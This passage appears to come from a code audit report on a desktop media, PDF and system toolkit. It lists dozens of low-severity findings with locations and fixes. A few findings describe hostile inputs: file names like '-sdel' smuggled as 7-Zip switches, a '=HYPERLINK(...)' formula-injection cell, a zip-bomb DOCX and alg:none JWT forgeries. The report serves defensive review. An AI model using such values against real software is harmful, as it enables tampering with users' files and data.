- Random-string fuzz (20,000 inputs per function) of parseCues, retimeAss, skeleton builders, parseHosts (and serialize round-trip), parseCron, parseCidr, detectType, parseBig, hexToText, processLines, parseConvert, parseCalc, resolveZone, minify*, formatXml, markdownSections found no crash except the documented `withLang` newline case.
- ExifTool argument building (`encodeValue`, `-E`, arg-file lines) and SQLite read-only gating hold up for quotes, `&`, `<`, newlines, leading `-`; `filterPath` handles `=`, `:`, `'`, `[`, `,` (ran ffmpeg with a path containing `=`).
- reviewer id: PA-21

### AUD-156 | Low | Replace Audio: unknown input duration produces an empty video with success

- where: `tools/media2.ts:173` (`-t p.duration.toFixed(3)`), `media.ts:63` (duration defaults to 0).
- what: when ffprobe reports no duration (some MKV/WebM/TS) `-t 0.000` is passed. Verified with ffmpeg 9.1: exit 0, output has 0 frames (4 KB file); the job reports done.
- fix: omit `-t` (use `-shortest` with `apad`ed audio) when `duration` is 0.
- effort: S
- reviewer id: TL-16

### AUD-157 | Low | Normalize Volume fails with "Result too large" on silent files

- where: `tools/audio.ts:230-240`.
- what: loudnorm pass 1 returns `input_i:"-inf"`, `target_offset:"inf"`; they are pasted into `measured_I=-inf…offset=inf` and ffmpeg errors (verified): the user sees `Result too large`. `JSON.parse(m[0])` is also unguarded.
- fix: if `!isFinite(Number(j.input_i))` throw "This file is silent; nothing to normalise".
- effort: S
- reviewer id: TL-17

### AUD-158 | Low | Cover art is dropped by Clean Up / Normalize / Change Volume / Speed / Fade / Reverse / Pitch on audio files

- where: `tools/audio.ts:27-30` (`mapForOutput`), `:32-39`.
- what: comment says "keep cover art for audio files" but `mapForOutput` returns `-vn` whenever `enc` has no `-c:v`, which is the case for every audio-only format (mp3, m4a, flac…). Output tracks lose their artwork without a note.
- fix: for mp3/m4a/flac map `0:v?` with `-c:v copy -disposition:v attached_pic` like Convert Audio does.
- effort: S
- reviewer id: TL-18

### AUD-159 | Low | Probe cache is never invalidated

- where: `media.ts:26-36`.
- what: results are cached by path for the lifetime of the app. If a file is edited/replaced at the same path (re-exported clip, re-run after fixing), duration/size/codec checks (Crop "area doesn't fit", target-size plan, merge "same format" test) use stale data.
- fix: key by `path|mtime|size` (e.g. `fileSize` + modified time command) or drop the cache after each job.
- effort: S
- reviewer id: TL-19

### AUD-160 | Low | Hash Files "Compare with" gives a false "does NOT match" for the common pasted formats

- where: `tools/files.ts:25-30`.
- what: only trims/lower-cases; `sha256sum` output (`<hash> *file.iso`), `SHA256: <hash>`, `0x…`, or hashes with spaces/colons never match, and the tool prints a red "✗ Does NOT match the expected checksum" for a good file.
- fix: extract the first `[0-9a-f]{8,128}` token (strip `:`/spaces) before comparing.
- effort: S
- reviewer id: TL-20

### AUD-161 | Low | `joinPath` collapses a UNC prefix, breaking tools when the output folder is a network share

- where: `backend.ts:155`, used by `tools/pdf.ts:128,133,477`, `tools/video.ts:610`.
- what: `.replace(/\\{2,}/g, "\\")` turns `\\server\share\…` into `\server\share\…` (root of the current drive). Split PDF, PDF to Images, Extract Frames write to the wrong place or fail when `outputRoot` is UNC; other tools use template strings and work.
- fix: only collapse after the first two characters.
- effort: S
- reviewer id: TL-21

### AUD-162 | Low | Registry `network` flags understate online behaviour

- where: `tools/ai/transcribe.tool.ts:11`, `blurfaces.tool.ts:44`, `removebg.tool.ts:66`, `tools/docs.ts:136` (Markdown to PDF), `docs.ts:155` (Office to PDF).
- what: Transcribe, Auto Blur and Remove Background are `network:"none"` although the note says they download models on first use (TTS, which behaves the same, is correctly `optional`). Markdown to PDF loads remote images (TL-04); LibreOffice may fetch linked images/OLE of an office/HTML document while converting `[INFERENCE]`. MCP hides `optional/required` tools when online is disallowed, so these still run and touch the network.
- fix: set `optional` (model download) / make Markdown remote loading explicit.
- effort: S
- reviewer id: TL-22

### AUD-163 | Low | Make PDF Searchable: cancelled file is reported "done", failed self-check leaves output listed

- where: `tools/ai/ocrpdf.tool.ts:160,181,191,223` (`return` instead of throwing Cancelled), `:241-246`.
- what: on Cancel the function returns normally, so that file is marked `done` (job then flips to cancelled but the file row stays "done" without output). When the final check throws "Do not use it", the bad PDF is already `addOutput`-ed and stays in the folder.
- fix: `throw new Cancelled()`-equivalent (`ctx.isCancelled()` → throw), and `removeFile(out)` before throwing on a failed check.
- effort: S
- reviewer id: TL-23

### AUD-164 | Low | Unzip silently explodes and deletes a lone `.tar` inside any archive

- where: `tools/docs.ts:253-257`.
- what: if the extracted folder contains exactly one file named `*.tar`, it is unpacked into the same folder and the `.tar` is removed, even for a ZIP/7z that really contains a tar the user wants; failure of the second pass is silent. Also exit code 1 (warnings, e.g. a locked target) is treated as total failure with an empty message.
- fix: only do this when the outer archive's extension is gz/bz2/xz/zst/tgz…; tolerate `code===1`.
- effort: S
- reviewer id: TL-24

### AUD-165 | Low | Files starting with `-` are parsed as 7-Zip switches

- where: `tools/p2b.ts:1178` (`… out, f.name` with cwd = file dir).
- what: Encrypt Files passes the bare file name; a file named `-sdel`, `-p123`, `-w…` is interpreted as a switch (no file is archived or an unexpected one is applied). Impact is limited to a failed run or odd behaviour, but file names are untrusted input.
- fix: pass `.\<name>` or insert `--` before the names.
- effort: S
- reviewer id: TL-25

### AUD-166 | Low | Spreadsheet JSON → XLSX writes untrusted strings starting with `=`/`+`/`-`/`@` as CSV cells (formula injection) `[INFERENCE]`

- where: `tools/p2b.ts:1238-1249`.
- what: JSON values go through `Papa.unparse` without prefixing, LibreOffice imports the temporary CSV; a value like `=HYPERLINK(...)` may become a live formula in the produced `.xlsx` (depends on the CSV import "evaluate formulas" default). Not tested.
- fix: prefix such cells with `'` or pass the "quoted field as text" flag (CSV filter token 8 `true`) / import with formula evaluation off.
- effort: S
- reviewer id: TL-26

### AUD-167 | Low | Compress PDF / Compress Images copy whole files through the webview

- where: `tools/pdf.ts:169-173`, `tools/images.ts:109-111`, `tools/images.ts:305`.
- what: "keep the original" is implemented as `writeFile(out, await readFile(src))`; a 1 GB PDF/TIFF crosses IPC twice and sits in JS memory.
- fix: add a native `copy_file` command.
- effort: S
- reviewer id: TL-27

### AUD-168 | Low | Wrong or stale UI text and notes

- where: `tools/pdf.ts:497` (note says OCR "coming in a later add-on", but Make PDF Searchable exists); `tools/images.ts:136` ("Transparent areas become white in JPEG and BMP": `encodeImage("bmp")` only does `format=bgr24`, no flatten, so transparent pixels show their raw RGB, usually black); `tools/pdf.ts:352-367` page numbers "1 / 12" uses `total = pages - skip` while numbering starts at `start`, so with "Start at 5" it reads "5 / 12" for the first page.
- effort: S
- reviewer id: TL-28

### AUD-169 | Low | GIF to MP4 forces 25 fps

- where: `tools/p2b.ts:224`.
- what: the background `color=` source has no `r=` so the overlay output follows 25 fps; 10/15/50 fps GIFs get uneven duplication/dropping, so animation timing changes. `[INFERENCE: not run]`
- fix: `color=c=…:s=WxH:r=<source fps>` (probe `p.fps`).
- effort: S
- reviewer id: TL-29

### AUD-170 | Low | Crop PDF only sets the CropBox; "cut pages down to an area" leaves the removed content in the file

- where: `pdfedit.ts:61-71`; tool text `index.ts:109`.
- what: the cropped-away area is still extractable (copy text, Extract Images, any viewer ignoring CropBox). Users crop to hide private parts and share the file.
- fix: state it in the UI, or offer "flatten (render)" like Redact.
- effort: S
- reviewer id: TL-30

### AUD-171 | Low | Split PDF ranges: duplicate/overlapping ranges overwrite each other, empty list "succeeds"

- where: `tools/pdf.ts:123-130`.
- what: output name is derived from first/last page only, so `1-3, 1-3` (or `2,2`) writes the same file twice; an empty/whitespace `ranges` string yields an empty folder reported as done. Remove PDF Metadata (`p2b.ts:967-971`) does not remove annotation authors/embedded files/page thumbnails `[INFERENCE]`.
- fix: validate non-empty list, dedupe names with an index.
- effort: S
- reviewer id: TL-31

### AUD-172 | Low | Several click handlers drop rejections: no feedback, state left half-done

- where: KeyField.svelte:26-30 (`removeKey` failure → nothing, key still shown as stored), Home.svelte:54-59 and FileTool.svelte:42-57 (`expandPaths` failing on an unreadable folder → silent), JobView.svelte:23-26 (`clipboard.writeText` → silent), Settings.svelte:45-48 (`defaultOutputRoot`), SettingsMcp.svelte:20-24, 38-42 (`applyMcp()` / `mcpToken(true)` rejection: switch flipped, nothing shown, "New token created" toast never fires but old token may be gone), Keybinds.svelte:86-141 (`applyHotkey` rejecting rather than returning a string → `propose`/`resetAll`/`toggleGlobal` unhandled; `toggleGlobal` is not guarded by `busy`, so a double-click races two registrations), TitleBar.svelte:19-20
- what: Each is `async` and awaits a Tauri call without try/catch. A failure is an unhandled promise rejection, and the user sees no message. Several of these are write operations (remove key, change hotkey, rotate token).
- repro: e.g. Add folder → choose a folder the process cannot read → nothing happens, no toast.
- fix: Wrap in try/catch with `toast(String(e))`. Disable the toggle while `busy`.
- effort: S
- reviewer id: UA-09

### AUD-173 | Low | Image/PDF/model operations that destroy data have no confirmation

- where: SettingsAi.svelte:171 (Delete model), SettingsEngines.svelte:98 (Roll back), SettingsMcp.svelte:101 ("Ask again" drops a trust), Settings.svelte (Clear recents, fine)
- what: Model delete (`ai_model_delete`) removes a multi-hundred-MB download in one click with no confirm and no Recycle Bin step (the stated rule is "nothing deleted permanently"). Roll back swaps the active engine immediately. Models are re-downloadable, so Low.
- fix: Confirm with the size ("Delete 1.2 GB? You can download it again."), or move to Recycle Bin.
- effort: S
- reviewer id: UA-10

### AUD-174 | Low | PdfPage re-renders on every resize event and hides render failures

- where: app/src/components/PdfPage.svelte:13-33
- what: `<svelte:window onresize={() => draw()}>` runs a full page render and PNG data-URL encode (up to the device pixel ratio) for every resize event during a drag. The `token` check drops stale results but not the work. `draw()` is un-awaited. If `doc.getPage`/`renderPage` rejects (document destroyed during a tool switch, corrupt page), it is an unhandled rejection and `img` stays empty or shows the previous document's page, with no message. A large data URL per render is also churn for the garbage collector.
- repro: Open a PDF in Crop/Redact, then drag the window edge. Close the tool mid-render: console rejection.
- fix: Debounce resize (150 ms), `try/catch` in `draw` with an error line, and clear `img` when `doc` changes.
- effort: S
- reviewer id: UA-11

### AUD-175 | Low | BoxLayer: pointer sequence not cancel-safe, throws on externally reset boxes, mouse-only

- where: app/src/components/BoxLayer.svelte:39-73, 77, 86-92
- what: No `onpointercancel`/`onlostpointercapture`, so a cancelled gesture (touch, alt-tab mid-drag) leaves `op` set, and the next pointermove keeps resizing the stale box. `moveP`/`upP` dereference `boxes[op.i]` without a check. If the parent replaces `boxes` mid-drag (page change), that throws a TypeError per event. The resize path with `ratio` sets `b.h` without clamping to the overlay, so a stamp can leave the page. Boxes cannot be created, moved or deleted by keyboard (the delete button is `display:none` until hover and has no focus style).
- fix: Handle `pointercancel`; guard `if (!b) { op = null; return; }`; clamp; make boxes focusable with arrow-key move and Delete.
- effort: M
- reviewer id: UA-12

### AUD-176 | Low | Keyed `{#each}` over values that can repeat

- where: SettingsMcp.svelte:82 (`(e)` over `mcp.errors`), 188 (`l.t + l.tool + l.client + l.ms` for log rows), Notifications.svelte:26, 58 (`(a.label)`), Palette.svelte, JobsDrawer (ok)
- what: Svelte 5 throws `each_key_duplicate` in dev and mis-reuses DOM in prod when two items share a key. Two identical errors, two calls from the same client to the same tool finishing within the same millisecond and the same duration (parallel agent jobs, `maxJobs` up to 8), or two actions with the same label all qualify.
- fix: Key by an id/index (`(l.id)`, `(i)`), and de-duplicate `mcp.errors`.
- effort: S
- reviewer id: UA-13

### AUD-177 | Low | Accessibility gaps

- where: Palette.svelte:96-111 (results are plain divs: no `role=listbox/option`, no `aria-activedescendant`, so the highlighted row is visual only); NetworkBadge.svelte:11 (`aria-label` on a plain `span` is ignored by most screen readers); SettingsAi.svelte:128-134 and Setup.svelte (the "Plan" text is not a label for the segmented buttons); Setup.svelte:106 (modal overlay has no Esc and does not make the background inert, so global shortcuts and Tab-from-outside still reach the app underneath); WatermarkPreview.svelte:157 (error `small` lacks `role="alert"`); BoxLayer (see UA-12)
- fix: Add roles/labels as above; set `inert` on the app root while Setup is open.
- effort: S
- reviewer id: UA-15

### AUD-178 | Low | Ctrl+Enter (tool.start) fires behind open modals

- where: app/src/components/FileTool.svelte:88-90, 93
- what: The handler is on `window` and only checks `!job`. While the Jobs drawer, Model/Engine dialog or MCP prompt (all `showModal()` dialogs) is open, Ctrl+Enter starts the job in the tool underneath without the user seeing it. `start()` still validates `problem`, so this is only a surprise start with already-configured options.
- fix: Ignore when `document.querySelector("dialog[open]")` or `ui.setup` is set.
- effort: S
- reviewer id: UA-16

### AUD-179 | Low | Minor state and UX issues in the remaining components

- where / what:
  - SettingsAi.svelte:75 and Setup.svelte:200: Enter in the address field commits the URL, and the following `change` event commits it again, so the server model list is fetched twice.
  - WatermarkPreview.svelte:49-52: if the logo image fails to load, `logo = null` and the preview silently shows no watermark (no error). Lines 24-28: the image cache keeps every decoded image of the batch alive until the panel closes.
  - EngineDialog.svelte:23: "From github.com/yt-dlp/yt-dlp" is hard-coded for whatever engine `d.id` is.
  - SettingsEngines.svelte:96: the Install button is not disabled while the engine dialog is already open for that engine.
  - Keybinds.svelte:33: the 4 s `setTimeout` in `note()` is never cleared (harmless leak).
  - ProviderKey.svelte:42 / KeyField.svelte:26: double-click Save sends the key twice (button not disabled while saving).
  - Notifications: the grouped box (more than 3 notes) only shows the first 2 actions per note, so a "Details" action on a failed note is not reachable there.
- fix: Small guards as described.
- effort: S

## Not issues (checked)
- XSS: no `{@html}` in the slice. Client names, tool names, errors, filenames, notification text are all text nodes.
- Secrets: KeyField keeps the draft in a password input, shows only the stored hint, and the backend trims and stores it in Credential Manager. Nothing from the keys is logged or toasted in this slice (apart from UA-02).
- Object URLs: Adjust/CompressImages/Stabilize/CompressVideo revoke on replacement and in `onDestroy` (except the aliasing in UA-01). Timers and processes are cancelled in effect cleanups and `onDestroy`. Keybinds/TitleBar/PixelTest remove their listeners and intervals.
- Double-click Start: `startJob` sets `st.jobId` synchronously and the view swaps to JobView, so a second click or key repeat cannot start a second job.
- Tool switch mid-job: jobs live in the global `jobs` list and are re-attached through `toolStates[...].jobId`.
- reviewer id: UA-17

### AUD-180 | Low | Storage Explorer: delete always re-scans the entire drive and has no guard for system folders; key handling and listener leak

- where: app/src/components/tools/system/StorageTool.svelte:75-87 (`remove` → `scan()`), :139 (treemap `onmousedown` only), :29-31 (`listen` without guard)
- what:
  1. After every deletion `scan()` re-scans the whole root (minutes on a big drive), clears the tree and loses the user's drill-down position. It rescans whatever is currently in the text box if the user edited the path.
  2. Any entry can be deleted, including `Windows`, `Program Files` or `Users` when scanning a drive root. The confirm dialog is generic.
  3. Treemap tiles open on mouse-down only (no keyboard activation, `<g>` has `tabindex=-1`).
  4. If the component is destroyed before `listen()` resolves, the listener is never removed (same pattern in DiskSpeedTool.svelte:31-37).
  5. Leaving the tool mid-scan or mid-test does not cancel the backend job (Storage scan, DiskSpeed writing up to 1 GB).
- fix: Remove the node from the in-memory tree after a successful recycle and refresh sizes. Refuse (or double-confirm) well-known system paths. Add `role="button"` plus keyboard handlers. Use `onMount` cleanup that awaits the unlisten promise. Cancel jobs in `onDestroy`.
- effort: M
- reviewer id: UB-14

### AUD-181 | Low | Eject: "Eject all" has no confirmation or busy state and reports success after failures

- where: app/src/components/tools/system/EjectTool.svelte:48-59, :67
- what: `ejectAll` never sets `busy`, so a double click starts two concurrent loops and individual Eject buttons stay enabled. There is no confirmation (unlike single eject), and it always toasts "Eject finished", even if drives failed or are still busy (the error is left in the banner).
- fix: Set `busy` for the duration, confirm once, and summarise "2 ejected, 1 failed".
- effort: S
- reviewer id: UB-15

### AUD-182 | Low | Clipboard history tool: 1-second full-list polling, blob-URL leaks, destructive buttons without confirmation or error handling

- where: app/src/components/tools/system/ClipboardTool.svelte:17-33, :42-48 (poll), :62-77 (`pin`/`del`/`clearAll`)
- what: Every second the whole entry list (including full text of every entry) is fetched over IPC. `thumbs[e.id]` is set only after the image arrives, so each tick starts another `clipboardImage` request for the same entry and pushes another blob URL into `urls` (revoked only on destroy), and deleted images' URLs are never revoked. "Clear unpinned" and "Delete" act instantly with no confirmation and no undo, and `pin`, `del`, `clearAll` have no `catch` (unhandled rejection, no feedback).
- fix: Poll only a version counter or listen to an event, track in-flight thumbnail requests, revoke on delete, confirm "Clear unpinned", try/catch with a toast.
- effort: S
- reviewer id: UB-16

### AUD-183 | Low | Web page to PDF fails for URLs with a malformed percent escape

- where: app/src/components/tools/WebPdfTool.svelte:32-37 (`nameFor` → `decodeURIComponent(path)`) called inside `go()` try at :47
- what: A path such as `/a%E0%A4%A` makes `decodeURIComponent` throw `URIError: URI malformed`. The whole conversion is aborted with that raw message. The file name derived can also end in a space or dot (stripped by Windows) after `.slice(0,120)`, and `wait` is not clamped to the 0-15 range typed by the user.
- fix: Wrap the decode in try/catch (fall back to the raw segment), trim trailing dots/spaces, clamp `wait`.
- effort: S
- reviewer id: UB-17

### AUD-184 | Low | Tag Editor leaks cover images in the temp folder and can show a stale cover

- where: app/src/components/tools/TagEditorTool.svelte:83-92 (`showCover`), :140-142 (`onchange` only for checked)
- what: Each selection writes `cover-<time>.jpg` (extracted from the user's audio) to the temp dir and never deletes it. Several fast selections race and an older (slower) extraction overwrites `coverPreview`, since there is no sequence guard. Unchecking a file leaves its cover displayed. Adding a large folder runs `ffprobe` per file serially with no progress and no cancel.
- fix: Delete the temp file after loading, add a `gen` guard, clear or recompute the preview on uncheck, show progress.
- effort: S
- reviewer id: UB-18

### AUD-185 | Low | Metadata: dropping or opening another file silently discards staged edits; save can throw unhandled

- where: app/src/components/tools/MetadataTool.svelte:81-105 (`loadPath` sets `pending = []`), :127 (`onDrop`), :200-204 (`saveChanges`/`stripAll` call `target()` outside the try)
- what: Staged edits (even a long list) disappear when a file is dropped on the window by accident, with no prompt. In `saveChanges`, `await target(...)` (`makeOutputDir`/`uniquePath`) is outside `write()`'s try/catch, so a failure gives an unhandled rejection and no message. "Overwrite the original" stays ticked for later saves.
- fix: Confirm before replacing the current file when `pending.length`; move `target()` into the try; reset `overwrite` after each save or use a per-save confirm.
- effort: S
- reviewer id: UB-19

### AUD-186 | Low | Organize: one click moves everything in Downloads with no confirmation; undo is lost when you leave the tool

- where: app/src/components/tools/OrganizeTool.svelte:56-58 (default folder = parent of the output root = Downloads), :86-104 (`apply`), `undo` is component state
- what: The tool opens on the user's Downloads and "Organize N files" is enabled immediately, with no confirmation. Undo exists, but `undo` lives in the component, so switching tools (or any reload) loses the only way back. Any file type, including executables and shortcuts, moves. `siteOf` reads the Zone.Identifier stream of every file in parallel (`Promise.all`, unbounded concurrency on big folders).
- fix: Persist the undo list (module level or temp journal), add a one-line confirmation with counts, bound concurrency.
- effort: S
- reviewer id: UB-20

### AUD-187 | Low | System Info PDF export leaves a temporary HTML in the user's output folder and in the Recycle Bin

- where: app/src/components/tools/system/SysInfoTool.svelte:91-112
- what: The print HTML (with serial numbers, user name, IP addresses if privacy is off) is written to the visible output folder, then `recycle([tmp])` moves it to the Recycle Bin, where it stays. If the process dies between write and recycle, the file remains. `exportAs` failures are only toasted via `saveAndShow`, but `copyText` in "Copy for support ticket" has no catch.
- fix: Write the temp HTML into the app temp dir and remove it with `removeFile`.
- effort: S
- reviewer id: UB-21

### AUD-188 | Low | Coordinate tool: reverse-geocode races and sends every click to Nominatim

- where: app/src/components/tools/CoordinateTool.svelte:38-46 (`nominatim`), :47-62 (`set`)
- what: Each map click sends the exact coordinates to nominatim.openstreetmap.org automatically (no consent beyond the tool being online). Two quick clicks run concurrently (both compute `wait` from the same `lastReq`), so the second response can arrive first and the first address (for another point) overwrites `address`. The throttle is not serialised, which violates the 1 req/s policy under fast clicking.
- fix: Serialise through a promise chain, ignore stale responses with a sequence number, and offer "look up address" as a button.
- effort: S
- reviewer id: UB-22

### AUD-189 | Low | Transcribe preview transcodes a whole file when you merely select it

- where: app/src/components/tools/ai/TranscribeTool.svelte:226-260 (`loadPreview`), :215-222 (effect)
- what: Selecting a file that isn't directly playable (any video, WMA, etc.) starts a full ffmpeg audio transcode to a temp M4A before the user did anything. Clicking through a list starts several in parallel with no cancel. Direct-playable files up to 200 MB are read fully into memory as a Blob. The stale-result guard only drops the output, it doesn't kill the ffmpeg process.
- fix: Preview on demand (play button) and cancel the process on selection change.
- effort: S
- reviewer id: UB-23

### AUD-190 | Low | TTS reads DOCX through `7z` with unbounded output

- where: app/src/components/tools/ai/TtsTool.svelte:99-104
- what: `runCapture("7z", ["e","-so","-y", path, "word/document.xml"])` captures the full stdout in memory. A crafted DOCX whose `document.xml` is a zip bomb can exhaust memory. The cancelled error also shows in red as "Cancelled." (`error = "Cancelled."`).
- fix: Cap the extracted size (e.g. `-so` piped with a byte limit, or check the entry size via `7z l -slt` first).
- effort: S
- reviewer id: UB-24

### AUD-191 | Low | CSV/SQLite exports and Extractor/CleanLinks small correctness issues

- where: app/src/lib/sqliteview.ts:352-356 (`csvField`), app/src/components/tools/SqliteViewerTool.svelte:150-165; app/src/components/tools/CleanLinksTool.svelte:76; app/src/components/tools/UrlTool.svelte:16; app/src/components/tools/JwtTool.svelte:42-50
- what:
  1. `toCsv` doesn't neutralise leading `= + - @`, so exporting an untrusted database to CSV produces formula-injection cells (MockData has the option, SQLite viewer doesn't).
  2. `URL_RE` stops at `)`, so `https://en.wikipedia.org/wiki/Foo_(bar)` is truncated to `…Foo_(bar` and shown as "Already clean" (copying it gives a broken link).
  3. URL decode replaces `+` by space for any input, so decoding a path or a base64-ish query value gives wrong text without a notice.
  4. JWT tool shows green "✓ Valid, expires in …" for tokens whose signature was never verified, including `alg:none` forgeries. The word "Valid" refers to the dates only.
- fix: Prefix risky cells with `'` (optionally), balance parentheses in `URL_RE`, make `+` handling an option, label the JWT status "Not expired (signature not checked)".
- effort: S
- reviewer id: UB-25

### AUD-192 | Low | Keyboard and screen-reader gaps on several interactive lists

- where: app/src/components/tools/system/EnvVarsTool.svelte:291 (`<tr onclick>` not focusable, so variables can't be selected by keyboard); app/src/components/tools/ai/TranscribeTool.svelte (file rows `role=button`, only Enter handled, not Space); app/src/components/tools/system/StorageTool.svelte:139; app/src/components/tools/PdfSignTool.svelte (placing a signature is pointer-only); app/src/components/tools/converters/timedate/ZonePicker.svelte (`aria-controls="zp-list"` id duplicated when two pickers are mounted, no `aria-activedescendant`)
- fix: Add focusable rows/buttons with Enter+Space handling, give list ids a unique suffix.
- effort: S
- reviewer id: UB-26

### AUD-193 | Low | Misc robustness and notices

- where:
  - app/src/components/tools/QrTool.svelte:36-49 (`savePng`/`saveSvg` have no try/catch; PNG size isn't clamped to the advertised 64-4096, so 100000 fails silently); QrTool.svelte:96 (Wi-Fi password shown in a plain text input); QrTool.svelte:51-74 (double-click on "Choose image" runs two ffmpeg jobs)
  - app/src/components/tools/DownloadTool.svelte:50-66 and :176-178 (Enter and paste both trigger `fetchInfo`; out-of-order replies overwrite `info`; remote `info.thumb` is loaded from any host chosen by the site JSON)
  - app/src/components/tools/ExifViewerTool.svelte:52 (reads the entire image into memory; multi-GB TIFF/RAW)
  - app/src/components/tools/ai/translatorState.svelte.ts:85 (`live` defaults to true: pasted text is sent to DeepL after 700 ms without a click)
  - app/src/components/tools/ai/AskDocTool.svelte (dropping files adds them and uploads all passages to the cloud embedding endpoint at once when the cloud engine is chosen; two overlapping `addPaths` calls lose documents because both start from the same `docs`; Enter sends during IME composition)
  - app/src/components/tools/ai/BlurFacesTool.svelte:414-421 (`previewClip`: `uniquePath/tempDir` is outside the try, so a failure leaves `busy` true forever)
  - app/src/components/tools/system/CleanKeyboardTool.svelte:23 (100 ms IPC poll) and :38 (no upper clamp in the UI; the backend clamps to 24 h)
  - app/src/components/tools/PdfOrganizeTool.svelte (Delete pages has no undo; unsaved page edits are lost silently on tool switch) and PdfSignTool/PdfFormTool/PdfRedactTool (`doc` pdf.js documents are not destroyed on unmount)
  - app/src-tauri/tauri.conf.json:28 (`"csp": null`: no CSP at all. Both `{@html}` uses (QrTool.svelte:108, WifiTool.svelte:109) only render `qrcode`-generated SVG and are safe today, but any future XSS would have full IPC; observed, outside this slice)
- fix: Per item as above; add try/catch around save paths, a sequence guard for `fetchInfo`, and a restrictive CSP.
- effort: M
- reviewer id: UB-27

### AUD-194 | Low | Vacuous or environment-dependent assertions in e2e scripts

- where: app/scripts/mcp-test.mjs:111 (`Array.isArray(a?.enum ?? b?.enum ?? [1])` is always true); mcp-test.mjs:~270 (`A && B || waitFor(...)` precedence: the "answered as an SSE stream" check passes whenever the job starts, whatever the response type); system-test.mjs:~244 (`return wifiCount >= 0`, and the loop body runs only if the machine has saved Wi-Fi profiles); system-test.mjs (Display Control returns true when no DDC monitor; Uninstall test needs ≥10 installed apps and ≥20 leftover folders; Eject list only inspected when drives exist); mcp-test.mjs:~105 ("tools/list = registry's exposable tools" compares against the app's own `exposableTools()`, so it cannot detect a wrong filter); unit/tooltips.test.ts:~16 (`m(c) <= 56 || c.length <= 4`, `b.endsWith("name".slice(-3))`); mcp.test.ts:193 (`result && true`)
- what: these pass without proving what their name says; the environment-dependent ones fail on a clean VM or CI image.
- fix: assert the content type separately, drop the `?? [1]`, seed a Wi-Fi/startup fixture or skip explicitly with a printed SKIP.
- effort: S
- reviewer id: TS-15

### AUD-195 | Low | Brittle hard-coded numbers and a test that rewrites a tracked file

- where: app/scripts/release-smoke.mjs:217 (`EXPECT_VERSION = "0.21.0"`), :222-226 (160 tools, per-category counts), system-test.mjs:75 ("160 tools, System has 20"), gen-tools-md.mjs:109 (version in the generated text), README.md:6; release-smoke.mjs:231 writes `app/test/release.png`, which is tracked (git status shows it modified)
- what: every added tool or version bump makes the smoke test fail until several files are edited by hand; the screenshot churns the tree on each run and can include whatever the window shows. release-smoke has no `try/finally`, so a thrown error leaves the `mcp.enabled=true` settings written for the MCP probe until the final restore statement, which is then skipped.
- fix: derive the version from tauri.conf.json and counts from the registry; write the screenshot to the ignored `test/out/` and untrack `release.png`.
- effort: S
- reviewer id: TS-16

### AUD-196 | Low | .gitignore gaps and repo hygiene

- where: app/.gitignore (only `test/shots/`, `test/out/`, `test/download.png`); app/scripts/p2-shots.mjs:7 and p2b-shots.mjs:9 (default outputs `test/shots-p2`, `test/shots-p2b` are not ignored); .gitignore:3-20 (`secrets.*`, `credentials*.json`, `*.key`, `build/`, `out/`, `tmp/`, `temp/` would silently ignore a source file such as `src/lib/secrets.ts`); AUDIT-PHASE6.md is tracked (the `/PHASE*.md` rule does not match it) and, judging by the header of audit-regress.test.ts, lists still-unfixed vulnerabilities (TS-01..04) in the public repo [INFERENCE: file content not read by instruction]
- what: untracked screenshot folders can be committed by `git add .`; the broad ignore globs can hide new files; the unfixed-vulnerability write-up is published.
- fix: add `test/shots*/`; anchor the secret patterns to the repo root or to `*.pem` etc.; move the audit report out of the public tree until fixed.
- effort: S
- reviewer id: TS-17

### AUD-197 | Low | build-portable does not verify that kit.exe matches the version it names

- where: app/scripts/build-portable.mjs:17-25,41-51
- what: the zip is named from `tauri.conf.json` while `target/release/kit.exe` is whatever was built last; bumping the version and running only this script produces `Kit_<new>_x64-portable.zip` with the old binary. `7z` output is discarded (`stdio: "ignore"`, though a non-zero exit still throws). Resource globs are turned into regexes by hand (only `*`), silently copying nothing for an unmatched pattern (`n` counts entries but nothing fails when a required engine is missing).
- fix: read the exe's version resource (or compare mtimes with tauri.conf.json), require the engines (`ffmpeg.exe`, `qpdf.exe`, `7z.exe`, `exiftool.exe`, `kit-mcp.exe`) to exist before zipping.
- effort: S
- reviewer id: TS-18

### AUD-198 | Low | Bundled GPL FFmpeg and other engine licenses are not shipped with the installer

- where: app/scripts/fetch-engines.sh:14-18 (copies only `.exe`/`.dll`, `7-Zip-License.txt`); tauri.conf.json resources
- what: the installer/zip contain a GPL FFmpeg build and qpdf/ExifTool but only the 7-Zip license text. [INFERENCE] The README says licenses are listed in the app under Settings; I did not check that screen, and GPL distribution normally also needs the license text/source offer next to the binaries.
- fix: copy the engines' LICENSE/NOTICE files into `bin/` (`bin/*.txt` is already bundled) and link the source in README.
- effort: S
- reviewer id: TS-19

### AUD-199 | Low | Undocumented tooling dependencies and small robustness issues in scripts and mocks

- where: app/scripts/e2e.mjs:34-45 and make-fixtures-*.py (need Python with Pillow, PyMuPDF (`fitz`), python-docx, openpyxl, python-pptx, numpy; no requirements file); app/scripts/mock-llm.mjs:12 (`JSON.parse(raw)` of a bad body throws inside an async handler and kills the process); mock-crypto.mjs:36 default port 8124, mock-oauth 8788, mcp 39877/39878, CDP 9333-9335 fixed; mock-engines.mjs:34-63 (archives "built once, reused" are not rebuilt when `bin/` changes); unit/deepl.test.ts:223 (`mkdtempSync` never removed); cdp.mjs:6-10 (first page matching the URL regex, no timeouts, no `ws.onclose` handling); portable-test.mjs:35-66 (compares the whole HKCU `Run` key and `%TEMP%\kit*` before/after, so any other program touching them gives a false FAIL); engine-update-test.mjs:46 (reads the real `%APPDATA%\Kit\encoders.json`); `KIT_ENGINES_DIR`/`KIT_NO_SETUP` (src-tauri/src/engines.rs:65, lib.rs:610) are honoured in release builds too
- fix: add `requirements-dev.txt`, make the mocks tolerant (try/catch, port 0), clean temp dirs in `finally`.
- effort: S
- reviewer id: TS-20

## Tools run

| Tool | Result |
|---|---|
| `cargo audit` (advisory DB of 1689 advisories, 460 crates) | 0 vulnerabilities, 1 warning: `chrono 0.4.46` is unmaintained (RUSTSEC-2026-0543; also pulled in by `lopdf`; alternatives `time`/`jiff`; no fix available) |
